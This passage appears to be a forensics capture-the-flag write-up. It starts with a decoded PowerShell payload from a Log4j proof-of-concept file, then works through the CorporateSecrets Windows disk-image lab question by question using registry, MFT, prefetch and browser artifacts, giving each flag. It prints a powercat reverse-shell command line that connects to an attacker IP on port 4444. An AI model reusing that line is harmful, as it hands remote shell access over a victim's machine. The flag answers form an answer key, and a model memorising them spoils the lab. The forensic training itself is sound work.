In `/poc/Log4jRCE.java`, I find a malicious code executed by powershell
![image](https://hackmd.io/_uploads/ByvBi4dDfe.png)
I decrypt the encrypt payload and find the value of powercat
![image](https://hackmd.io/_uploads/ryxdi4uvfe.png)
>-c 192.168.191.253 -p 4444 -e cmd 
## Q15 In the player's oldest Minecraft save (earliest creation timestamp), how many distinct dimensions did the player visit, including the Overworld? (numeric)
![image](https://hackmd.io/_uploads/HkETh4dDfx.png)
>1
## Q16 Matrix_1999 is the key! -> What is the mojangClientToken stored in the Keystore?
`The directory /home/rafael/.local/share/keyrings/ contains the password and secret key storage files (Keyring Database) for the GNOME Keyring password management system on Linux.` I export those file and move it in my Linux system
![image](https://hackmd.io/_uploads/S1t2mruwMe.png)
then I use these commands 
![image](https://hackmd.io/_uploads/B14WEHOPfg.png)
Seahorse (officially named "Passwords and Keys" in the system) is the official graphical user interface (GUI) application for managing passwords and security keys in the GNOME desktop environment on Linux. I open it with the password of raphael
![image](https://hackmd.io/_uploads/Hyy2XSdwzg.png)
# CorporateSecrets Lab
## Q1 What is the current build number on the system?
I use **OS version (SOFTWARE\Microsoft\Windows NT\CurrentVersion)** artifact to analyze
![image](https://hackmd.io/_uploads/rJy5jBgdfe.png)
then I open Registry Explorer 
![image](https://hackmd.io/_uploads/r1yW3SedGl.png)
>16299
## Q2 How many users are there?
In the same folder with OS version artifact, it has ProfileList folder contains profile of the user, I navigate to this folder
![image](https://hackmd.io/_uploads/BJjVpSxuzg.png)
>6
## Q3 What is the CRC64 hash of the file "fruit_apricot.jpg"?
I use `7z` command to calculate CRC64 of the file 
![image](https://hackmd.io/_uploads/rk6ekLlOMx.png)
> ED865AA6DFD756BF
## Q4 What is the logical size of the file "strawberry.jpg" in bytes?
I analyze it by `ls` command
![image](https://hackmd.io/_uploads/H1tXJ8e_zl.png)
> 72448
## Q5 What is the processor architecture of the system? (one word)
I navigate to **SYSTEM/ControlSet001/Control/Session Manager/Environment/**, which contains detailed processor architecture information
![image](https://hackmd.io/_uploads/rJNIgLgOze.png)
>AMD64
## Q6 Which user has a photo of a dog in their recycling bin?
I find the dog photo in this SID
![image](https://hackmd.io/_uploads/H1iFxIx_Me.png)
then I match it with Profile in hive SOFTWARE
![image](https://hackmd.io/_uploads/H1IAlIgdGg.png)
>hansel.apricot
## Q7 What type of file is "vegetable"? Provide the extension without a dot.
I identify with magic bytes
![image](https://hackmd.io/_uploads/BkvUZUguGl.png)
>7z
## Q8 What type of girls does Miriam Grapes design phones for (Target audience)?
I export the file contains browser history artifact of mozilla Firefox 
![image](https://hackmd.io/_uploads/rJPrf8edzx.png)
then I found the answer
![image](https://hackmd.io/_uploads/SJQcMUldfg.png)
>VSCO
## Q9 What is the name of the device?
I check it in ComputerName artifact **(SYSTEM\CurrentControlSet\Control\ComputerName\ComputerName)**
![image](https://hackmd.io/_uploads/BJYzXLeOzl.png)
>DESKTOP-3A4NLVQ
## Q10 What is the SID of the machine?
I navigate to ProfileList folder in SYSTEM hive and copy its SID of the machine
![image](https://hackmd.io/_uploads/SyujXUlOfg.png)
> S-1-5-21-2446097003-76624807-2828106174
## Q11 How many web browsers are present?
There are Edge, Google Chrome, Mozilla Firefox, Internet Explorer and Tor Browser in Program folder 
![image](https://hackmd.io/_uploads/ryR64Lgdzg.png)
> 5
## Q12 How many super secret CEO plans does Tim have? (Dr. Doofenshmirtz Type Beat)
I export secret file in Tim's Document Folder 
![image](https://hackmd.io/_uploads/rkHUB8xdGl.png)
The answer is
![image](https://hackmd.io/_uploads/BkQ_HLedGl.png)
but there is 1 hidden plan 
![image](https://hackmd.io/_uploads/SkCWL8x_zl.png)
> 4 
## Q13 Which employee does Tim plan to fire? (He's Dead, Tim. Enter the full name - two words - space separated)
The answer also contains in previous question
> Jim Tomato
## Q14 What was the last used username? (I didn't start this conversation, but I'm ending it!)
the lasteusedusername in **(SOFTWARE/Microsoft/Windows NT/CurrentVersion/Winlogon)**
![image](https://hackmd.io/_uploads/Hku08Le_Ml.png)
>jim.tomato
## Q15 What was the role of the employee Tim was flirting with?
I found the answer in Mozilla Firefox History
![image](https://hackmd.io/_uploads/B1HzK8e_Gl.png)
> secretary
## Q16 What is the SID of the user "suzy.strawberry"?
![image](https://hackmd.io/_uploads/B1htFIe_Me.png)
>1004
## Q17 List the file path for the install location of the Tor Browser.
![image](https://hackmd.io/_uploads/HkzCFUxuzl.png)
>C:\Program1
## Q18 What was the URL for the Youtube video watched by Jim?
I inspect browser history of Jim 
![image](https://hackmd.io/_uploads/BJ5Nc8lOMe.png)
> https://www.youtube.com/watch?v=Y-CsIqTFEyY
## Q19 Which user installed LibreCAD on the system?
In Downloads folder of miriam.grapes, it demonstrate that the user downloads that file
![image](https://hackmd.io/_uploads/B1yNi8xuMg.png)
> miriam.grapes
## Q20 How many times "admin" logged into the system?
I use **SAM hive and user information artifact (SAM\Domains\Account\Users)**
![image](https://hackmd.io/_uploads/ByGdnIgOGg.png)
>10
## Q21 What is the name of the DHCP domain the device was connected to?
I inspect in **Network Interfaces artifacts (SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces)**
![image](https://hackmd.io/_uploads/S1uFTUeuGe.png)
> fruitinc.xyz
## Q22 What time did Tim download his background image? (Oh Boy 3AM . Answer in MM/DD/YYYY HH:MM format (UTC).)
I check metadata of the image and adjust time zone
![image](https://hackmd.io/_uploads/HJ2qAIeuzx.png)
## Q23 How many times did Jim launch the Tor Browser?
For this question, I use **UserAssist artifact(NTUSER.DAT\Software\Microsoft\Windows\Currentversion\Explorer\UserAssist{GUID}\Count)**
![image](https://hackmd.io/_uploads/B1jIxveuMe.png)
I find any browser run at **/Program1** folder because it's where Tor browser installed
>2 
## Q24 There is a png photo of an iPhone in Grapes's files. Find it and provide the SHA-1 hash.
I extract this file  
![image](https://hackmd.io/_uploads/H1ZXMPlOMg.png)
then I run `binwalk` , found it also has embedded png file 
![image](https://hackmd.io/_uploads/rJtTzwg_ze.png)
I use `foremost` to recover this file and calculate its sha1 hash
![image](https://hackmd.io/_uploads/BJDWXPxufe.png)
>537fe19a560ba3578d2f9095dc2f591489ff2cde
## Q25 When was the last time a docx file was opened on the device? (An apple a day keeps the docx away. Answer in UTC, YYYY-MM-DD HH:MM:SS)
I inspect with **Recent Files artifact (NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs)** and found 
![image](https://hackmd.io/_uploads/Bkd2XwgdGx.png)
> 2020-04-11 23:23:36
## Q26 How many entries does the MFT of the filesystem have?
>219904
## Q27 Tim wanted to fire an employee because they were ......?(Be careful what you wish for)
![image](https://hackmd.io/_uploads/rJKLIDl_fl.png)
>stinky
## Q28 What cloud service was a Startup item for the user admin?
I use **Autostart Program artifact(NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Run)**
![image](https://hackmd.io/_uploads/BJ77uvlOze.png)
>OneDrive
## Q29 Which Firefox prefetch file has the most runtimes? (Flag format is )
I placed the prefetch folder in the C:\Windows path, then opened WinPrefetchView and ran an analysis.
![image](https://hackmd.io/_uploads/SJkl6PgdMg.png)
>FIREFOX.EXE-A606B53C.pf/21
## Q30 What was the last IP address the machine was connected to?
It is also contained in Network Interfaces artifact
![image](https://hackmd.io/_uploads/B1WVAveOfg.png)
>192.168.2.242
## Q31 Which user had the most items pinned to their taskbar?
**C:\Users\USERNAME\AppData\Roaming\Microsoft\Internet Explorer\Quick Launch\User Pinned\TaskBar** contains the pinned items.
![image](https://hackmd.io/_uploads/HkENy_guMx.png)
>admin
## Q32 What was the last run date of the executable with an MFT record number of 164885? (Format: MM/DD/YYYY HH:MM:SS (UTC).)
I use MFTCmd to parse `$MFT` file 
![image](https://hackmd.io/_uploads/rJGNxue_zg.png)
then, I use TimelineExplorer to filter the entry number 164885
![image](https://hackmd.io/_uploads/SkKUe_g_Me.png)
Final, I check lastruntime of this file in WinPrefetchView
![image](https://hackmd.io/_uploads/B1i5xOe_fe.png)
change the time to UTC
>04/12/2020 02:32:09
## Q33 What is the log file sequence number for the file "fruit_Assortment.jpg"?
>1276820064
## Q34 Jim has some dirt on the company stored in a docx file. Find it, the flag is the fourth secret, in the format of <"The flag is a sentence you put in quotes">. (Secrets, secrets are no fun) 
I analyze all file contained in Jim's recycle bin and found `RQ1FSDY.docx`, the file ‘Content.xml’ is atypical and it isn't a part of the docx file.
![image](https://hackmd.io/_uploads/S1bHUug_zg.png)
I inspect the file and known it's Microsoft Word file
![image](https://hackmd.io/_uploads/S1X0OOxOGe.png)
Then, I change extension and open it with Word
![image](https://hackmd.io/_uploads/HkYlt_xdMg.png)
>Customer data is not stored securely 
## Q35 In the company Slack, what is threatened to be deactivated if the user gets their email deactivated?
> kneecaps
